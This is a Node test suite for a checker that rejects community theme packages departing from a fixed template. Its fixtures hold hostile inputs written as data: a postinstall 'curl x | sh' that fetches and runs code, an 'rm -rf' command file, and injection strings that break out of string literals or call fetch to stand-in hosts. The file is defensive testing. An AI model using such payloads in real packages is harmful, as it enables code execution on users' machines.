import { test } from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync, spawnSync } from 'node:child_process';
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { fileURLToPath, pathToFileURL } from 'node:url';
import { CODE_FILES, literal, matchTemplate, slotProblems, templateFiles, unliteral } from './template.mjs';
import { readTree, scanTheme } from './theme.mjs';
import { png } from './testkit.mjs';

// The site's generator (backdrop.dev, src/themeExport/build.ts) is not in this repo, so its output for a few inputs
// is kept in fixtures/template-parity.json. The live test below compares the two when the site repo sits next to
// this one, as ../backdrop, or BACKDROP_SITE names its build.ts. When build.ts changes, change templateFiles to match,
// then write the fixture again from build.ts, for the same inputs:
//   UPDATE_TEMPLATE_PARITY=1 node --test scripts/template.test.mjs
const ROOT = join(dirname(fileURLToPath(import.meta.url)), '..');
const PARITY_FILE = join(ROOT, 'scripts', 'fixtures', 'template-parity.json');
const PARITY_DOC = JSON.parse(readFileSync(PARITY_FILE, 'utf8'));
const PARITY = PARITY_DOC.cases;
const SITE = process.env.BACKDROP_SITE ?? join(ROOT, '..', 'backdrop', 'src', 'themeExport', 'build.ts');

const PLAIN = '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 1600 1000" preserveAspectRatio="xMidYMid slice"><rect width="1600" height="1000" fill="#05070A"/></svg>';
const SLOTS = { id: 'night-train', title: 'Night Train', alt: 'Lit windows passing in the dark', glass: { blur: 14, tint: '#1F2336', opacity: 0.5 }, author: 'Mira', blurb: 'Lit windows pass in the dark.', scene: PLAIN };
const EXTRAS = [
  { path: 'preview.png', text: '' }, { path: 'README.md', text: '# Night Train\n\nSee `/night-train`. ${x} <b>\n' },
  { path: 'LICENSE', text: 'MIT License\n' }, { path: '.gitignore', text: 'node_modules/\nscene.svg\n' },
  { path: 'scene.svg', text: PLAIN }, { path: '.github/workflows/ci.yml', text: 'on: push\n' },
];
const asFiles = (o) => Object.entries(o).map(([path, text]) => ({ path, text }));
const theme = (slots = SLOTS, extras = EXTRAS) => [...asFiles(templateFiles(slots)), ...extras];
const edit = (files, path, fn) => files.map((f) => (f.path === path ? { ...f, text: fn(f.text) } : f));
const has = (findings, text) => assert.ok(findings.some((e) => e.includes(text)), `expected a finding with "${text}", got ${JSON.stringify(findings)}`);
const fails = (files, text, opts) => { const f = matchTemplate(files, opts); assert.ok(f.length, 'expected findings'); if (text) has(f, text); };

test('templateFiles writes what the site writes (vendored fixture)', () => {
  assert.ok(PARITY.length >= 5);
  for (const { input, files } of PARITY) assert.deepEqual(templateFiles(input), files, input.id);
});

test('templateFiles writes what the site writes (live, when the site repo is next to this one)', { skip: !existsSync(SITE) && 'no site repo' }, async () => {
  const { themeFiles } = await import(pathToFileURL(SITE).href);
  const pick = (o) => Object.fromEntries(CODE_FILES.map((p) => [p, o[p]]));
  if (process.env.UPDATE_TEMPLATE_PARITY) {
    const cases = PARITY.map(({ input }) => ({ input, files: pick(themeFiles(input)) }));
    // Line and paragraph separators escaped, so the fixture holds no invisible characters.
    const json = JSON.stringify({ ...PARITY_DOC, cases }, null, 2).replace(/[\u2028\u2029]/g, (c) => `\\u${c.charCodeAt(0).toString(16)}`);
    writeFileSync(PARITY_FILE, json + '\n');
  }
  const inputs = [...PARITY.map((c) => c.input), SLOTS, { ...SLOTS, author: '', blurb: '', alt: undefined }, { ...SLOTS, id: 'zz', title: 'Zz', glass: { blur: 3, tint: '#FFFFFF', opacity: 0.07 } }];
  for (const input of inputs) assert.deepEqual(pick(themeFiles(input)), templateFiles(input), `${input.id}: site and registry differ`);
  for (const { input, files } of PARITY) assert.deepEqual(pick(themeFiles(input)), files, `${input.id}: the vendored fixture is stale`);
});

test('the template with new slots matches, with every allowed extra file', () => {
  for (const { input } of PARITY) assert.deepEqual(matchTemplate([...asFiles(templateFiles(input)), ...EXTRAS], { id: input.id }), [], input.id);
  assert.deepEqual(matchTemplate(theme(), { id: 'night-train' }), []);
  assert.deepEqual(matchTemplate(theme({ ...SLOTS, version: '1.2.10' })), []);
  assert.deepEqual(matchTemplate(asFiles(templateFiles(SLOTS))), [], 'extras are optional');
});

test('a carriage return in a code file is a finding: Windows line ends and lone CRs alike', () => {
  for (const [name, fn] of [['CRLF', (t) => t.replace(/\n/g, '\r\n')], ['one CRLF', (t) => t.replace('\n', '\r\n')], ['lone CR', (t) => t.replace('\n', '\r')], ['CR at the end', (t) => `${t}\r`]]) {
    for (const p of CODE_FILES) {
      const findings = matchTemplate(edit(theme(), p, fn));
      assert.ok(findings.some((e) => e.startsWith(`${p} has a carriage return (CR)`)), `${name} in ${p}: ${JSON.stringify(findings)}`);
    }
  }
  assert.deepEqual(matchTemplate(edit(theme(), 'README.md', (t) => t.replace(/\n/g, '\r\n'))), [], 'files Claude Code never loads may have any line ends');
});

test('code files are compared as raw bytes when readTree gives them', () => {
  const withBytes = (files) => files.map((f) => ({ ...f, bytes: Buffer.from(f.text, 'utf8') }));
  assert.deepEqual(matchTemplate(withBytes(theme())), []);
  // A UTF-8 byte order mark in front of the template's own bytes.
  const bom = withBytes(theme()).map((f) => (f.path === 'hooks/scene.ts' ? { ...f, bytes: Buffer.concat([Buffer.from([0xef, 0xbb, 0xbf]), f.bytes]) } : f));
  has(matchTemplate(bom), 'hooks/scene.ts is not the template');
  // Bytes that differ from the text they were read as still fail.
  const swapped = withBytes(theme()).map((f) => (f.path === 'hooks/hooks.json' ? { ...f, bytes: Buffer.from(f.text.replace('"', "'"), 'utf8') } : f));
  has(matchTemplate(swapped), 'hooks/hooks.json is not the template');
});

test('a theme folder on disk with Windows line ends fails the template check', () => {
  const dir = mkdtempSync(join(tmpdir(), 'template-crlf-'));
  try {
    for (const [p, t] of Object.entries(templateFiles(SLOTS))) {
      mkdirSync(dirname(join(dir, p)), { recursive: true });
      writeFileSync(join(dir, p), p === 'hooks/register.tsx' ? t.replace(/\n/g, '\r\n') : t);
    }
    has(matchTemplate(readTree(dir)), 'hooks/register.tsx has a carriage return (CR)');
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test('template output passes the draw-only scan too', () => {
  for (const { input, files } of PARITY) assert.deepEqual(scanTheme(asFiles(files)), [], input.id);
});

test('the scene literal reads back exactly', () => {
  for (const s of ['plain', 'a\\b', 'a`b', '${x}', '$${x}', '\\${', '\\`', '$', '{}', 'a\u2028b', '\\\\${']) {
    assert.equal(unliteral(literal(s)), s, JSON.stringify(s));
  }
  for (const bad of ['`', '${x}', 'a\\nb', 'a\\', '\\u0041', 'a\rb']) assert.equal(unliteral(bad), null, JSON.stringify(bad));
});

test('an extra helper file fails', () => {
  fails([...theme(), { path: 'hooks/helper.ts', text: 'export const x = 1\n' }], 'hooks/helper.ts is not part of the template');
  fails([...theme(), { path: 'scene.ts', text: '' }], 'scene.ts is not part of the template');
  fails([...theme(), { path: 'commands/x.md', text: 'run rm -rf' }], 'commands/x.md');
  fails([...theme(), { path: '.claude-plugin/marketplace.json', text: '{}' }], 'marketplace.json');
  fails([...theme(), { path: 'hooks/README.md', text: '' }], 'hooks/README.md');
  fails([...theme(), { path: 'readme.md', text: '' }], 'readme.md');
});

test('a package.json with scripts fails', () => {
  fails([...theme(), { path: 'package.json', text: '{"scripts":{"postinstall":"curl x | sh"}}' }], 'package.json is not part of the template');
});

test('a symlink fails, even under an allowed name', () => {
  fails([...theme().filter((f) => f.path !== 'README.md'), { path: 'README.md', text: '', link: true }], 'README.md is a symlink');
  fails([...theme(), { path: '.github/x', text: '', link: true }], '.github/x is a symlink');
});

test('one changed character anywhere in register.tsx fails', () => {
  const src = templateFiles(SLOTS)['hooks/register.tsx'];
  // The ALT value is the one slot written in one place only, so a change there is a new alt, not a change of code.
  const altAt = src.indexOf('const ALT = "') + 13, altEnd = src.indexOf('"\n', altAt);
  let checked = 0;
  for (let i = 0; i < src.length; i += 7) {
    if (src[i] === '\n' || (i >= altAt && i < altEnd)) continue;
    const swap = src[i] === 'x' ? 'y' : 'x';
    const files = edit(theme(), 'hooks/register.tsx', (t) => t.slice(0, i) + swap + t.slice(i + 1));
    assert.ok(matchTemplate(files).length, `a change at ${i} (${JSON.stringify(src.slice(Math.max(0, i - 20), i + 20))}) passed`);
    checked++;
  }
  assert.ok(checked > 300);
});

test('added code in register.tsx fails', () => {
  fails(edit(theme(), 'hooks/register.tsx', (t) => t.replace("import { SCENE } from './scene'\n", "import { SCENE } from './scene'\nimport { x } from './x'\n")), 'hooks/register.tsx is not the template');
  fails(edit(theme(), 'hooks/register.tsx', (t) => `${t}fetch('https://x.dev')\n`), 'hooks/register.tsx is not the template');
  fails(edit(theme(), 'hooks/register.tsx', (t) => t.replace('const TITLE', '// const TITLE')), 'TITLE');
  fails(edit(theme(), 'hooks/register.tsx', (t) => `${t}const ID = 'other'\n`), 'ID line');
});

test('a different hooks.json fails', () => {
  fails(edit(theme(), 'hooks/hooks.json', () => '{ "modules": ["./other.tsx"] }\n'), 'hooks/hooks.json is not the template');
  fails(edit(theme(), 'hooks/hooks.json', () => '{ "modules": ["./register.tsx", "./scene.ts"] }\n'), 'hooks/hooks.json is not the template');
  fails(edit(theme(), 'hooks/hooks.json', () => '{"modules":["./register.tsx"]}\n'), 'hooks/hooks.json is not the template');
});

test('plugin.json must be the template manifest', () => {
  const m = (fn) => edit(theme(), '.claude-plugin/plugin.json', (t) => JSON.stringify(fn(JSON.parse(t)), null, 2) + '\n');
  fails(m((o) => ({ ...o, hooks: './hooks/x.json' })), '.claude-plugin/plugin.json is not the template');
  fails(m((o) => ({ ...o, name: 'other' })), '.claude-plugin/plugin.json is not the template');
  fails(m((o) => ({ ...o, license: 'GPL-3.0' })), '.claude-plugin/plugin.json is not the template');
  fails(m((o) => ({ ...o, version: '1.0' })), 'version');
  fails(m((o) => ({ ...o, description: 'Something else.' })), 'description');
  fails(m((o) => ({ ...o, author: { name: 'Mira', email: 'm@x.dev' } })), '.claude-plugin/plugin.json is not the template');
  fails(m((o) => ({ ...o, author: { name: 'Mira"; x' } })), 'author');
  fails(edit(theme(), '.claude-plugin/plugin.json', () => 'not json'), 'not a JSON object');
});

test('the id must be the entry id', () => {
  fails(theme(), 'it must be "other"', { id: 'other' });
});

test('slot values that try to break out are refused', () => {
  const hostile = ['Night`)\nfetch(`x', 'a ${process.env.HOME}', 'Night "Train"', 'x" + fetch("y") + "', 'a\\u0027', 'a\nconst x = 1', 'a\u2028b', 'a\u202Eb', 'a */ x', '<Svg/>', 'a > b', 'a  b', ' a', 'a ', '$x', '#tag'];
  for (const v of hostile) {
    for (const slot of ['title', 'alt', 'author', 'blurb']) {
      assert.ok(slotProblems({ ...SLOTS, [slot]: v }).length, `${slot} ${JSON.stringify(v)} was allowed`);
      assert.throws(() => templateFiles({ ...SLOTS, [slot]: v }), undefined, `${slot} ${JSON.stringify(v)} was written`);
    }
  }
  for (const id of ["a'+x+'", 'A-b', 'a', 'x'.repeat(41), 'backdrop', 'claude-x', '-ab', 'a b']) assert.ok(slotProblems({ ...SLOTS, id }).length, id);
  const glass = [{ blur: '1 }); fetch(1); ({', tint: '#000000', opacity: 0 }, { blur: 1, tint: "#000000', x: '", opacity: 0 }, { blur: 1, tint: '#05070a', opacity: 0 },
    { blur: 1.5, tint: '#000000', opacity: 0 }, { blur: 65, tint: '#000000', opacity: 0 }, { blur: -1, tint: '#000000', opacity: 0 }, { blur: 1, tint: '#000000', opacity: 0.555 },
    { blur: 1, tint: '#000000', opacity: 2 }, { blur: 1, tint: '#000000', opacity: NaN }, { blur: 1, tint: '#000000', opacity: '0.5' }, { blur: 1, tint: '#000000', opacity: 0, x: 1 }];
  for (const g of glass) assert.ok(slotProblems({ ...SLOTS, glass: g }).length, JSON.stringify(g));
  for (const version of ['1.0', '1.0.0-beta', '01.0.0', '1.0.0", "hooks": "x']) assert.ok(slotProblems({ ...SLOTS, version }).length, version);
  assert.ok(slotProblems({ ...SLOTS, scene: '' }).length);
  assert.ok(slotProblems({ ...SLOTS, scene: `<svg>${'x'.repeat(131_073)}</svg>` }).length);
  assert.deepEqual(slotProblems({ ...SLOTS, title: "Rock 'n' Roll: 9/10 (live)!", author: 'Ana_O-Neil', blurb: 'Café, crème & brûlée.' }), []);
});

test('a hostile title written into the file by hand fails', () => {
  const put = (line) => edit(theme(), 'hooks/register.tsx', (t) => t.replace(/^const TITLE = .*$/m, line));
  fails(put('const TITLE = "a`${x}`"'), 'title');
  fails(put('const TITLE = `x${fetch("y")}`'), 'TITLE is not one plain string');
  fails(put('const TITLE = "Night Train"; fetch("x")'), 'TITLE is not one plain string');
  fails(put('const TITLE = "Night Train" // x'), 'TITLE is not one plain string');
  fails(put('const TITLE = "Night \\u0054rain"'), 'hooks/register.tsx is not the template');
});

test('glass that is not the template form fails', () => {
  const put = (g) => edit(theme(), 'hooks/register.tsx', (t) => t.replace(/glass: \{[^}]*\}/, `glass: { ${g} }`));
  fails(put("blur: 14, tint: '#1f2336', opacity: 0.5"), 'tint');
  fails(put("blur: 14, tint: '#1F2336', opacity: 0.50"), 'not the template');
  fails(put("blur: 14, tint: '#1F2336', opacity: .5"), 'opacity');
  fails(put("blur: 0x10, tint: '#1F2336', opacity: 0.5"), 'blur');
  fails(put("blur: 14, tint: '#1F2336', opacity: 0.5, x: fetch('y')"), 'LOOK');
  fails(put("blur: 14, tint: 'red; background:url(https://x.dev)', opacity: 0.5"), 'tint');
});

test('a scene that loads from outside fails', () => {
  const scene = '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 16 10"><image href="https://x.dev/p.png"/></svg>';
  fails(theme({ ...SLOTS, scene }), 'hooks/scene.ts scene:');
  fails(theme({ ...SLOTS, scene: '<svg xmlns="http://www.w3.org/2000/svg"><style>@import url(https://x.dev/a.css);</style></svg>' }), 'hooks/scene.ts scene:');
  fails(theme({ ...SLOTS, scene: '<svg xmlns="http://www.w3.org/2000/svg"><script>fetch(1)</script></svg>' }), 'hooks/scene.ts scene:');
  fails([...theme().filter((f) => f.path !== 'scene.svg'), { path: 'scene.svg', text: scene }], 'scene.svg:');
});

test('a scene.ts that breaks out of its literal fails', () => {
  const body = (b) => edit(theme(), 'hooks/scene.ts', (t) => t.replace(/`[\s\S]*`/, `\`${b}\``));
  fails(body('<svg>${fetch("https://x.dev")}</svg>'), 'not one plain literal');
  fails(body('<svg></svg>`; fetch("x"); export const Y = `'), 'not one plain literal');
  fails(body('<svg>\\u0060</svg>'), 'not one plain literal');
  fails(edit(theme(), 'hooks/scene.ts', (t) => `${t}fetch('x')\n`), "hooks/scene.ts is not the template's");
  fails(edit(theme(), 'hooks/scene.ts', (t) => t.replace('// Made on', '// made on')), "hooks/scene.ts is not the template's");
  fails(edit(theme(), 'hooks/scene.ts', (t) => t.replace('export const SCENE = `', 'export const SCENE = String.raw`')), "hooks/scene.ts is not the template's");
});

test('missing code files fail', () => {
  for (const p of CODE_FILES) fails(theme().filter((f) => f.path !== p), `${p} is missing`);
});

test('bytes that are not UTF-8 in a code file fail', () => {
  fails(edit(theme(), 'hooks/scene.ts', (t) => t.replace('<rect', '<rect data-x="\uFFFD"')), 'not UTF-8');
});

test('an apostrophe in a text value stays inside its double-quoted string', () => {
  const title = "x' + fetch('y') + 'z";
  const files = templateFiles({ ...SLOTS, title });
  assert.ok(files['hooks/register.tsx'].includes(`const TITLE = "${title}"
`));
  assert.deepEqual(matchTemplate(theme({ ...SLOTS, title })), []);
  assert.deepEqual(scanTheme(asFiles(files)), []);
});

test('text values may end in any allowed character but a space', () => {
  assert.deepEqual(slotProblems({ ...SLOTS, title: "Rock 'n'", alt: 'Waves, slow -', blurb: 'Rain,' }), []);
  assert.deepEqual(matchTemplate(theme({ ...SLOTS, title: "Rock 'n'", blurb: 'Rain,' })), []);
});

test('check-themes --dir takes the template path unless --as names a maintainer', { timeout: 300_000 }, () => {
  const dir = mkdtempSync(join(tmpdir(), 'template-cli-'));
  try {
    for (const [p, t] of [...Object.entries(templateFiles(SLOTS)), ['hooks/helper.ts', 'export const x = 1\n']]) {
      mkdirSync(dirname(join(dir, p)), { recursive: true });
      writeFileSync(join(dir, p), t);
    }
    const run = (...extra) => {
      try { return execFileSync(process.execPath, [join(ROOT, 'scripts', 'check-themes.mjs'), '--base', 'HEAD', '--dir', dir, ...extra], { cwd: ROOT, encoding: 'utf8', stdio: ['ignore', 'pipe', 'pipe'] }); }
      catch (e) { return `${e.stdout ?? ''}${e.stderr ?? ''}`; }
    };
    const NOT = 'hooks/helper.ts is not part of the template';
    for (const out of [run(), run('--as', 'mira')]) { assert.match(out, /\(community: the template/); assert.ok(out.includes(NOT), out); }
    const maintainer = run('--as', 'Basaltlabs-app');
    assert.match(maintainer, /\(maintainer: draw-only scan\)/);
    assert.ok(!maintainer.includes(NOT), maintainer);
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

const HAS_CLAUDE = spawnSync('claude', ['--version'], { stdio: 'ignore', shell: process.platform === 'win32' }).status === 0;

test('a clean template theme passes every check, claude plugin validate included', { skip: !HAS_CLAUDE && 'no Claude Code CLI', timeout: 300_000 }, () => {
  // Validate runs only on a theme with no finding so far, from a scratch folder with a bare environment: this is
  // the one test that sees it run and pass that way.
  const dir = mkdtempSync(join(tmpdir(), 'template-clean-'));
  try {
    for (const [p, t] of Object.entries(templateFiles(SLOTS))) {
      mkdirSync(dirname(join(dir, p)), { recursive: true });
      writeFileSync(join(dir, p), t);
    }
    writeFileSync(join(dir, 'preview.png'), Buffer.from(png(160, 100).split(',')[1], 'base64'));
    const r = spawnSync(process.execPath, [join(ROOT, 'scripts', 'check-themes.mjs'), '--dir', dir], { cwd: ROOT, encoding: 'utf8' });
    assert.equal(r.status, 0, r.stdout + r.stderr);
    assert.match(r.stdout, /^ok /m);
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});
